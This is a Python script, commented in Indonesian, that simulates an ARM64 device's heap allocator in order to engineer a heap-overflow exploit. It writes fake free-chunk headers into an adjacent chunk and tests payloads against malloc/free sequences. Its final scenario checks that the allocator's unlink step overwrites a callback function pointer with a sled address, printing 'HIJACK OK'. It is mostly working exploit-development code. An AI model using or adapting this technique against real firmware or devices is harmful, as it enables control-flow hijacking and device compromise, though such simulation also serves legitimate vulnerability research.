#!/usr/bin/env python3
# Simulator allocator DA2 — memori mentah, faithful ke dekode ARM64
# free chunk: {prev@0,next@8,size@0x10}; list anchor=0x40090190 (head.next @ +8)
ANCHOR = 0x40090190
SENT   = 0x40090190
DRAM_LO, DRAM_HI = 0x40000000, 0x73000000
CB     = 0x40090038   # dpc->cb  (blr x8, x8=[x19+0x38])
CBARG  = 0x40090030   # dpc->arg (x0=[x19+0x30])

class Crash(Exception): pass

class Sim:
    def __init__(self):
        self.mem = {}      # alamat -> qword (belum tertulis = 0)
        self.trace = []
        self.wild_reads = []

    def valid(self, a):
        return DRAM_LO <= a < DRAM_HI

    def r(self, a):
        if not self.valid(a):
            raise Crash(f"wild READ @{a:#x}")
        return self.mem.get(a, 0)

    def w(self, a, v, tag=""):
        if not self.valid(a):
            raise Crash(f"wild WRITE @{a:#x} = {v:#x} ({tag})")
        self.mem[a] = v & 0xFFFFFFFFFFFFFFFF
        self.trace.append(f"    w [{a:#x}] = {v:#x}  {tag}")

    # ---- malloc: first-fit dari head, sorted by addr ----
    def malloc(self, size, align=0):
        x8 = size + 0x10
        x8 = x8 if x8 > 0x18 else 0x18
        x8 = (x8 + 7) & ~7
        w24 = 0 if align == 0 else max(align, 0x10)
        x23 = x8 + w24
        a = self.r(ANCHOR + 8)          # head.next
        steps = 0
        while a != SENT:
            steps += 1
            if steps > 64: raise Crash("walk loop (list corrupt)")
            if not self.valid(a): raise Crash(f"walk: node @{a:#x} invalid")
            nxt = self.r(a + 8); sz = self.r(a + 0x10)
            if sz >= x23:
                self.consume(a, x23)
                return a + 0x10         # user ptr
            a = nxt
        raise Crash("OOM")

    def consume(self, a, x23):
        # unlink dulu (selalu): [next]=prev ; [prev+8]=next
        prev = self.r(a); nxt = self.r(a + 8); sz = self.r(a + 0x10)
        self.w(nxt, prev, "unlink [next]=prev")
        self.w(prev + 8, nxt, "unlink [prev+8]=next")
        self.w(a, 0, "clr"); self.w(a + 8, 0, "clr")
        if sz >= x23 + 0x18:
            # split: R' = a+x23; prev'=[nxt] (DEREF next sbg pointer!)
            x14 = self.r(nxt)                 # <- deref next (bisa crash)
            R = a + x23
            self.w(R, x14, "split R'.prev=*next")
            self.w(R + 0x10, sz - x23, "split R'.size")
            self.w(R + 8, nxt, "split R'.next")
            self.w(x14 + 8, R, "split [*next+8]=R'")
            self.w(nxt, R, "split [next]=R'")
            self.w(a + 0x10, x23, "alloc.size")
        self.w(a + 0x10, x23, "hdr+0x10")
        # header allocated: {base,size} @ [a],[a+8]
        self.w(a, a, "hdr.base"); self.w(a + 8, x23, "hdr.size")

    # ---- free(user ptr) ----
    def free(self, user):
        x8 = self.r(user - 0x10); x9 = self.r(user - 8)   # {base,size}
        self.w(x8 + 0x10, x9, "free [base+0x10]=size")
        x19 = x8
        # insert sorted: x8 = node pertama > x19
        x8 = self.r(ANCHOR + 0x50 - 0x10)  # head = [ANCHOR+8]... geser: head field di anchor+8
        x8 = self.r(ANCHOR + 8)
        steps = 0
        while x8 != SENT and x8 <= x19:
            steps += 1
            if steps > 64: raise Crash("insert walk loop")
            if not self.valid(x8): raise Crash(f"insert walk @{x8:#x}")
            x8 = self.r(x8 + 8)
        x10 = self.r(x8)                    # x8->prev
        self.w(x19 + 8, x8, "ins D.next=R")
        self.w(x19, x10, "ins D.prev")
        x12 = self.r(x8)
        self.w(x8, x19, "ins R.prev=D")
        x10 = self.r(x19)
        self.w(x12 + 8, x19, "ins [*R.prev+8]=D")
        # back-merge: if D.prev node ends at D
        if x10 != SENT and x10 != 0:
            x11 = self.r(x10 + 0x10)
            if x11 + x10 == x19:
                x12 = self.r(x19 + 8)
                self.w(x12, x10, "bm [D.next]=prev")
                self.w(x10 + 0x10, x11 + x9, "bm prev.size")
                x11b = self.r(x19)
                self.w(x11b + 8, x12, "bm [*D.prev+8]=next")
                x10 = x10
            else:
                x10 = x19
        else:
            x10 = x19
        # forward-merge
        x9 = self.r(x10 + 0x10)
        if x9 + x10 == x8 and x8 != SENT:
            x13 = self.r(x8 + 8); x11 = self.r(x8 + 0x10)
            x12 = self.r(x8)
            self.w(x13, x12, "fm [R.next]=R.prev")
            self.w(x10 + 0x10, x11 + x9, "fm size")
            x11b = self.r(x8)
            self.w(x11b + 8, x13, "fm [*R.prev+8]=R.next")

    def init_heap(self, base, size):
        self.w(ANCHOR, ANCHOR); self.w(ANCHOR + 8, ANCHOR)
        self.w(base + 0x10, size)
        # masukkan node awal via free()
        self.w(base, ANCHOR); self.w(base + 8, SENT)
        self.w(ANCHOR, base); self.w(ANCHOR + 8, base)

def scenario(tag, holes_size, overflow, next_events):
    s = Sim()
    TOP = 0x50000000
    s.init_heap(TOP, holes_size)
    s.trace.append(f" == {tag}")
    try:
        # data buf: calloc(1, file_size+4) -> need
        Duser = s.malloc(0x1404)
        D = Duser - 0x10
        R = D + 0x1418                       # chunk data 0x1418 -> neighbor R
        P, N, S = overflow
        # transport menulis melebihi buffer -> header R dioverwrite {P,N,S}
        s.w(R, P, "ovf0"); s.w(R + 8, N, "ovf8")
        if S is not None: s.w(R + 0x10, S, "ovf16")
        for kind, arg in next_events:
            if kind == 'malloc':
                p = s.malloc(arg)
                s.trace.append(f"   malloc({arg:#x}) -> {p:#x}")
            elif kind == 'freeD':
                s.free(D + 0x10)
                s.trace.append("   free(data)")
        return s
    except Crash as e:
        s.trace.append(f"   CRASH: {e}")
        return s

SLED = 0x42D9F190
DPC  = 0x40090028

# ---- event sequence yg mungkin terjadi setelah overflow ----
evs = {
  'free(D) saja':            [('freeD', 0)],
  'malloc(0x30)':            [('malloc', 0x30)],
  'malloc(0x100)':           [('malloc', 0x100)],
  'malloc(0x2000)':          [('malloc', 0x2000)],
  'free(D) + malloc(0x30)':  [('freeD', 0), ('malloc', 0x30)],
  'malloc(0x30) + free(D)':  [('malloc', 0x30), ('freeD', 0)],
}

payloads = {
  'P=dpc N=sled (saat ini)':        (DPC,  SLED, None),
  'P=sled N=cb S=tidak diset':      (SLED, CB,  None),
  'P=sled N=cb S=0x1418':           (SLED, CB,  0x1418),
  'P=sled N=cb S=0x38':             (SLED, CB,  0x38),
  'P=sled N=cb S=0x100':            (SLED, CB,  0x100),
  'P=cbarg N=sled S=0x1418':        (CBARG,SLED,0x1418),
  'P=sled N=cb S=0x1418 hole kecil':(SLED, CB,  0x1418),
}

for evname, ev in evs.items():
    print("=" * 66); print("EVENT:", evname)
    for name, pl in payloads.items():
        hole = 0x20000000
        s = scenario(name, hole, pl, ev)
        cb = s.mem.get(CB)
        crash = s.trace[-1].startswith('   CRASH')
        print(f"  {name:36s} cb={cb if not isinstance(cb,int) else hex(cb)} {'CRASH' if crash else 'ok'}")
    print()


# Skenario final yang dipatch: overflow {prev=sled, next=0x40090038, size=0x1418}
# lalu calloc(0x1404) dari AIO-SIG kedua consume node utuh.
print("\n=== SKENARIO PATCH: {prev=sled, next=cb, size=0x1418} + malloc need 0x1418 ===")
CB = 0x40090038
SLED = 0x42D9F190

def fresh():
    s = Sim()
    TOP = 0x400A0000
    s.w(ANCHOR, ANCHOR); s.w(ANCHOR+8, TOP)
    s.w(TOP, ANCHOR); s.w(TOP+8, SENT); s.w(TOP+0x10, 0x1000000)
    return s

s = fresh()
D = s.malloc(0x1404)            # data buf -> dari TOP
R = D + 0x1418 - 0x10           # node remainder (node addr = user D-0x10+0x1418)
R = (D - 0x10) + 0x1418
try:
    # overflow tulis fake free header di R
    s.w(R, SLED); s.w(R+8, CB); s.w(R+0x10, 0x1418)
    # trigger: calloc(0x1404) -> need 0x1418 -> consume R utuh
    buf2 = s.malloc(0x1404)
    print("buf2 node:", hex(buf2-0x10), "== R?", buf2-0x10 == R)
    print("cb  =", hex(s.r(CB)))
    print("[sled+8] =", hex(s.r(SLED+8)))
    print("=> HIJACK OK" if s.r(CB) == SLED else "=> GAGAL")
    for t in s.trace: print(t)
except Crash as e:
    print("CRASH:", e)
